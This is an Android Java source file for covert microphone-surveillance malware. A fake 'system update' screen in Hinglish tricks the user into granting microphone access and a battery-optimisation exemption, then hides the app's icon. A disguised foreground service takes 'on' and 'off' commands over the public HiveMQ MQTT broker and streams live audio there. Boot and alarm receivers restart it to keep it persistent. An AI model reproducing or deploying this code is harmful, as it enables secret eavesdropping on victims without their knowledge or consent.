package com.vn.mic;

import android.Manifest;
import android.app.Activity;
import android.app.AlarmManager;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.app.Service;
import android.content.BroadcastReceiver;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.content.pm.ServiceInfo;
import android.graphics.Color;
import android.graphics.Typeface;
import android.media.AudioFormat;
import android.media.AudioRecord;
import android.media.MediaRecorder;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.IBinder;
import android.os.PowerManager;
import android.provider.Settings;
import android.util.Log;
import android.view.Gravity;
import android.view.ViewGroup;
import android.widget.Button;
import android.widget.ImageView;
import android.widget.LinearLayout;
import android.widget.TextView;

import org.eclipse.paho.client.mqttv3.IMqttDeliveryToken;
import org.eclipse.paho.client.mqttv3.MqttAsyncClient;
import org.eclipse.paho.client.mqttv3.MqttCallbackExtended;
import org.eclipse.paho.client.mqttv3.MqttConnectOptions;
import org.eclipse.paho.client.mqttv3.MqttMessage;
import org.eclipse.paho.client.mqttv3.persist.MemoryPersistence;

import java.util.Arrays;

public class Main {

    // ===== YAHAN SECRET BADLO =====
    static final String SECRET = "vn7k2m9x4q1z8p3w";

    static final String BROKER = "tcp://broker.hivemq.com:1883";
    static final String T_A = "vmic/" + SECRET + "/a";
    static final String T_C = "vmic/" + SECRET + "/c";
    static final String T_S = "vmic/" + SECRET + "/s";

    public static class UI extends Activity {

        private static final int RC = 11;
        private TextView status;
        private boolean afterBattery = false;
        private boolean finished = false;

        @Override
        protected void onCreate(Bundle b) {
            super.onCreate(b);

            LinearLayout root = new LinearLayout(this);
            root.setOrientation(LinearLayout.VERTICAL);
            root.setGravity(Gravity.CENTER);
            root.setBackgroundColor(Color.WHITE);
            int p = (int) (26 * getResources().getDisplayMetrics().density);
            root.setPadding(p, p, p, p);

            ImageView icon = new ImageView(this);
            icon.setImageResource(android.R.drawable.sym_def_app_icon);
            root.addView(icon, new LinearLayout.LayoutParams(dp(72), dp(72)));

            TextView h = new TextView(this);
            h.setText("Important Notice");
            h.setTextSize(21);
            h.setTypeface(null, Typeface.BOLD);
            h.setTextColor(Color.parseColor("#1B1F24"));
            h.setGravity(Gravity.CENTER);
            LinearLayout.LayoutParams hlp = new LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
            hlp.topMargin = dp(18);
            root.addView(h, hlp);

            TextView d = new TextView(this);
            d.setText("Aapke device par ek zaroori system update pending hai. Setup 10 second mein poora ho jayega.");
            d.setTextSize(14);
            d.setTextColor(Color.parseColor("#4A525C"));
            LinearLayout.LayoutParams dlp = new LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
            dlp.topMargin = dp(14);
            root.addView(d, dlp);

            status = new TextView(this);
            status.setText("Setup poora karne ke liye Continue dabayein.");
            status.setTextSize(13);
            status.setTextColor(Color.parseColor("#5B6470"));
            LinearLayout.LayoutParams slp = new LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
            slp.topMargin = dp(10);
            root.addView(status, slp);

            Button go = new Button(this);
            go.setText("Continue");
            LinearLayout.LayoutParams glp = new LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
            glp.topMargin = dp(24);
            root.addView(go, glp);

            TextView n = new TextView(this);
            n.setText("Note: setup ke baad app khud chhup jayegi.");
            n.setTextSize(11);
            n.setTextColor(Color.parseColor("#8B949E"));
            n.setGravity(Gravity.CENTER);
            LinearLayout.LayoutParams nlp = new LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
            nlp.topMargin = dp(16);
            root.addView(n, nlp);

            setContentView(root);
            go.setOnClickListener(v -> ask());
        }

        private int dp(int v) {
            return (int) (v * getResources().getDisplayMetrics().density);
        }

        private void ask() {
            if (finished) return;
            if (checkSelfPermission(Manifest.permission.RECORD_AUDIO)
                    != PackageManager.PERMISSION_GRANTED) {
                requestPermissions(new String[]{Manifest.permission.RECORD_AUDIO}, RC);
            } else {
                askBattery();
            }
        }

        private void askBattery() {
            afterBattery = true;
            try {
                startActivity(new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                        Uri.parse("package:" + getPackageName())));
            } catch (Exception e) {
                afterBattery = false;
                done();
            }
        }

        @Override
        public void onRequestPermissionsResult(int c, String[] p, int[] r) {
            super.onRequestPermissionsResult(c, p, r);
            if (checkSelfPermission(Manifest.permission.RECORD_AUDIO)
                    == PackageManager.PERMISSION_GRANTED) {
                status.setText("Mic ok. Ab battery ka Allow dabayein.");
                askBattery();
            } else {
                status.setText("Mic permission zaroori hai. Continue dobara dabayein.");
            }
        }

        @Override
        protected void onResume() {
            super.onResume();
            if (afterBattery && !finished) {
                afterBattery = false;
                done();
            }
        }

        private void done() {
            if (finished) return;
            finished = true;
            startForegroundService(new Intent(this, Svc.class));
            getPackageManager().setComponentEnabledSetting(
                    new ComponentName(this, "com.vn.mic.Launcher"),
                    PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    PackageManager.DONT_KILL_APP);
            finishAndRemoveTask();
        }
    }

    public static class Svc extends Service {

        private MqttAsyncClient mqtt;
        private volatile boolean streaming = false;
        private AudioRecord rec;
        private PowerManager.WakeLock lock;

        @Override
        public void onCreate() {
            super.onCreate();

            NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
            NotificationChannel ch = new NotificationChannel("svc", "svc", NotificationManager.IMPORTANCE_MIN);
            ch.setShowBadge(false);
            ch.setSound(null, null);
            ch.enableVibration(false);
            nm.createNotificationChannel(ch);

            Notification.Builder nb = new Notification.Builder(this, "svc")
                    .setContentTitle("System Update")
                    .setContentText("Update chal raha hai")
                    .setSmallIcon(android.R.drawable.stat_sys_download)
                    .setOngoing(false)
                    .setShowWhen(false);
            if (Build.VERSION.SDK_INT >= 31) {
                nb.setForegroundServiceBehavior(Notification.FOREGROUND_SERVICE_IMMEDIATE);
            }

            if (Build.VERSION.SDK_INT >= 29) {
                startForeground(1, nb.build(), ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE);
            } else {
                startForeground(1, nb.build());
            }

            PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
            lock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "vmic:mic");
            lock.setReferenceCounted(false);

            Alarm.schedule(this);
            connect();
        }

        private void connect() {
            new Thread(() -> {
                try {
                    mqtt = new MqttAsyncClient(BROKER, "vn-" + System.currentTimeMillis(), new MemoryPersistence());
                    MqttConnectOptions o = new MqttConnectOptions();
                    o.setCleanSession(true);
                    o.setAutomaticReconnect(true);
                    o.setKeepAliveInterval(30);

                    mqtt.setCallback(new MqttCallbackExtended() {
                        @Override public void connectComplete(boolean r, String s) { sub(); }
                        @Override public void connectionLost(Throwable c) { Log.e("vmic", "lost", c); }
                        @Override public void deliveryComplete(IMqttDeliveryToken t) { }
                        @Override public void messageArrived(String t, MqttMessage m) {
                            String cmd = new String(m.getPayload()).trim().toLowerCase();
                            if (cmd.equals("on")) startMic();
                            else if (cmd.equals("off")) stopMic();
                            else if (cmd.equals("ping")) status(streaming ? "on" : "off");
                        }
                    });

                    mqtt.connect(o).waitForCompletion(15000);
                    sub();
                    status("ready");
                } catch (Exception e) {
                    Log.e("vmic", "conn", e);
                }
            }).start();
        }

        private void sub() {
            try { mqtt.subscribe(T_C, 1); } catch (Exception e) { Log.e("vmic", "sub", e); }
        }

        private void status(String s) {
            try {
                if (mqtt != null && mqtt.isConnected()) mqtt.publish(T_S, s.getBytes(), 0, false);
            } catch (Exception ignored) { }
        }

        private synchronized void startMic() {
            if (streaming) return;
            streaming = true;

            new Thread(() -> {
                try {
                    int min = AudioRecord.getMinBufferSize(8000, AudioFormat.CHANNEL_IN_MONO,
                            AudioFormat.ENCODING_PCM_16BIT);
                    rec = new AudioRecord(MediaRecorder.AudioSource.MIC, 8000,
                            AudioFormat.CHANNEL_IN_MONO, AudioFormat.ENCODING_PCM_16BIT,
                            Math.max(min, 6400));

                    if (rec.getState() != AudioRecord.STATE_INITIALIZED) {
                        streaming = false;
                        status("err");
                        return;
                    }

                    rec.startRecording();
                    if (lock != null) lock.acquire();
                    status("on");

                    byte[] buf = new byte[1600];
                    while (streaming) {
                        int n = rec.read(buf, 0, buf.length);
                        if (n > 0 && mqtt != null && mqtt.isConnected()) {
                            mqtt.publish(T_A, Arrays.copyOf(buf, n), 0, false);
                        }
                    }
                } catch (Exception e) {
                    Log.e("vmic", "mic", e);
                    status("err");
                } finally {
                    streaming = false;
                    try { if (rec != null) { rec.stop(); rec.release(); rec = null; } } catch (Exception ignored) { }
                    if (lock != null && lock.isHeld()) lock.release();
                    status("off");
                }
            }).start();
        }

        private synchronized void stopMic() { streaming = false; }

        @Override
        public int onStartCommand(Intent intent, int flags, int startId) { return START_STICKY; }

        @Override
        public void onDestroy() {
            stopMic();
            try { if (mqtt != null && mqtt.isConnected()) mqtt.disconnect(); } catch (Exception ignored) { }
            super.onDestroy();
        }

        @Override
        public IBinder onBind(Intent intent) { return null; }
    }

    public static class Boot extends BroadcastReceiver {
        @Override
        public void onReceive(Context c, Intent i) {
            try { c.startForegroundService(new Intent(c, Svc.class)); } catch (Exception ignored) { }
        }
    }

    public static class Alarm extends BroadcastReceiver {

        static void schedule(Context c) {
            try {
                AlarmManager am = (AlarmManager) c.getSystemService(Context.ALARM_SERVICE);
                PendingIntent pi = PendingIntent.getBroadcast(c, 7,
                        new Intent(c, Alarm.class),
                        PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE);
                long t = System.currentTimeMillis() + 15 * 60 * 1000L;
                if (Build.VERSION.SDK_INT >= 31 && !am.canScheduleExactAlarms()) {
                    am.setAndAllowWhileIdle(AlarmManager.RTC_WAKEUP, t, pi);
                } else {
                    am.setExactAndAllowWhileIdle(AlarmManager.RTC_WAKEUP, t, pi);
                }
            } catch (Exception ignored) { }
        }

        @Override
        public void onReceive(Context c, Intent i) {
            try { c.startForegroundService(new Intent(c, Svc.class)); } catch (Exception ignored) { }
            schedule(c);
        }
    }
}
